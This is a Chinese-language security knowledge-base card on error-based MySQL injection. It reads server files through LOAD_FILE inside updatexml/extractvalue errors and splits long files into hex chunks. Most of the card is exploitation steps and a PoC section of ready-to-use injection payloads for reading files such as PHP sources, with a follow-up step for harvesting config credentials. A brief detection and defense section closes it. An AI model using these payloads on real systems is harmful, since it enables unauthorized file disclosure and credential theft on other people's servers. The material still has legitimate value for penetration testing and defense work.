---
id: web-generic-sqli-error-based-load-file-read-hex-chunked
title: 报错注入 + LOAD_FILE 读服务器文件：updatexml/extractvalue 拼 0x7e 把文件内容带进 XPATH 报错，hex 编码分段规避报错长度与编码问题
type: scenario
domain: web
path: web/generic/sqli
technique: error-based-load-file-read-hex-chunked
tags:
- sqli
- mysql
- error-based
- load-file
- updatexml
- extractvalue
- file-read
- hex
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1452
  verified_at: '2026-12-21T03:30:46+08:00'
  notes: 已对照原文与截图核对：updatexml/extractvalue 拼 0x7e 经 XPATH 报错带出 LOAD_FILE 内容（图示 ~<?php phpinfo();?>admin~）、hex 编码分段读提示与原文一致；新增 hex 分段为原文明确提出的思路（示例语句为按原文提示整理的写法，卡内已标注）；原文未给版本，未设 affected_versions。
url: /docs/web/generic/sqli/web-generic-sqli-error-based-load-file-read-hex-chunked/
draft: false
kb_aliases:
- 报错注入读文件
- updatexml load_file
- extractvalue load_file
- LOAD_FILE 报错回显
- hex 分段读取文件
---

## 一句话结论

当 SQL 注入没有 UNION 回显位、但页面会回显数据库报错时，可以用 `updatexml(0,concat(0x7e,(LOAD_FILE('路径')),0x7e),0)` 或 `extractvalue(1,concat(0x7e,(select (LOAD_FILE('路径'))),0x7e))` 把服务器文件内容带进 `XPATH syntax error` 错误信息里；文件内容长或有编码问题时，改用 `hex()` 编码后分段读取（原文提示：报错长度受限或文件编码问题，推荐 hex 编码分段读）。

## 原理

- **报错通道**：`updatexml`/`extractvalue` 的 XPath 非法时报 `ERROR 1105 (HY000): XPATH syntax error: '...'`，错误串里会带上非法 XPath 的拼接内容；用 `0x7e`（`~`）做前后分隔，便于在错误里定位文件内容。
- **LOAD_FILE 读文件**：MySQL 的 `LOAD_FILE(path)` 读服务器上文件（需 FILE 权限；`secure_file_priv` 非空时只能读其规定目录；文件不存在/无权限返回 NULL）。
- **原文实例**：注入 `... group_name='1')and (extractvalue(1,concat(0x7e,(select (LOAD_FILE('D:/1.php'))),0x7e)))-- -`，页面返回 `SQLSTATE[HY000]: General error: 1105 XPATH syntax error: '~<?php phpinfo();?>admin~'`——直接把 `D:/1.php` 的内容 `<?php phpinfo();?>admin` 带出。
- **长度与编码限制**：updatexml/extractvalue 的报错回显长度有限（约 32 字符），长文件会被截断；二进制或非 ASCII 编码内容也可能显示乱码。原文建议用 `hex()` 编码文件内容再分段读取（hex 结果是纯可见字符，且可按段 substr）。
- **和 UNION 读文件的区别**：UNION + load_file 需要列数匹配且有回显位；报错注入不依赖回显列，只要错误信息回显即可，因此适合无 UNION 的注入点。

## 触发条件

- SQL 注入可执行子查询且页面（或可读日志）回显数据库报错信息。
- 当前数据库账号有 FILE 权限；`secure_file_priv` 为空或允许读取目标目录。
- 知道目标文件绝对路径（可先用 isnull(load_file()) 做存在性扫描）。

## 利用步骤

1. 确认报错回显与 FILE 权限（如 `and updatexml(1,concat(0x7e,@@version,0x7e),1)`）。
2. 用 extractvalue/updatexml 包 LOAD_FILE 读文件：
   `... and extractvalue(1,concat(0x7e,(select (LOAD_FILE('D:/1.php'))),0x7e))-- -`
3. 若内容被截断或乱码：改为读 `hex(LOAD_FILE('路径'))`，并用 `substr`/`mid` 分 16~30 字符一段逐段带出（如 `extractvalue(1,concat(0x7e,(select hex(substr(LOAD_FILE('路径'),1,16))),0x7e))`），再本地 hex 还原。
4. 读到的内容若是 webshell 或配置，可继续读配置文件取绝对路径/凭据。

## PoC

```sql
-- updatexml 形式
select * from user where username = '' and updatexml(0,concat(0x7e,(LOAD_FILE('D:/1.php')),0x7e),0)

-- extractvalue 形式
select * from user where id=1 and (extractvalue(1,concat(0x7e,(select (LOAD_FILE('D:/1.php'))),0x7e)))

-- 原文实例的错误回显（img02）
-- SQLSTATE[HY000]: General error: 1105 XPATH syntax error: '~<?php phpinfo();?>admin~'

-- 长文件/编码问题：hex 后分段读（思路示例）
... and extractvalue(1,concat(0x7e,(select hex(substr(LOAD_FILE('D:/1.php'),1,16))),0x7e))
```

## 变体与关联

- **关联（同通道读文件）**：[[web-generic-sqli-mysql-union-load-file-read]]（UNION + load_file 回显读文件，需列数匹配）；[[web-generic-sqli-error-based-extraction]]（updatexml/extractvalue/floor/exp 报错通道总卡）；[[web-generic-sqli-mysql-exp-error-injection-dump]]（exp(~(select)) 溢出报错也能带 load_file 内容）；[[web-generic-sqli-mysql-load-file-no-select-if-blind]]（select 被过滤时盲注读 load_file）。
- **关联（前置/后续）**：[[web-generic-sqli-isnull-load-file-file-existence-oracle]]（先 isnull(LOAD_FILE()) 扫文件是否存在）；[[web-generic-sqli-dnslog-oob-exfiltration]]（无回显无报错时用 LOAD_FILE UNC 做 DNS 带外）。
- **变体**：无报错回显时换时间盲注逐位读 `load_file`；hex → 分段 → 还原的流程可套到任意报错函数（floor、exp）。
- **边界**：无 FILE 权限或 secure_file_priv 受限时 LOAD_FILE 返回 NULL（报错里是 `~NULL~` 或无内容）；报错长度限制需分段；路径必须已知或可猜。

## 检测与防御

- **检测**：SQL 日志/请求参数中出现 `updatexml`、`extractvalue`、`LOAD_FILE(`、`hex(substr(LOAD_FILE`；错误页出现 `XPATH syntax error` 且内容含文件路径/源码片段；数据库账号读取非业务文件。
- **防御**：参数化查询修复注入；业务 DB 账号不授 FILE 权限，`secure_file_priv` 设 NULL/专用目录；关闭数据库详细报错回显（生产环境 display_errors/自定义错误页）；WAF 拦截 updatexml/extractvalue/load_file 等关键字；文件系统最小权限。
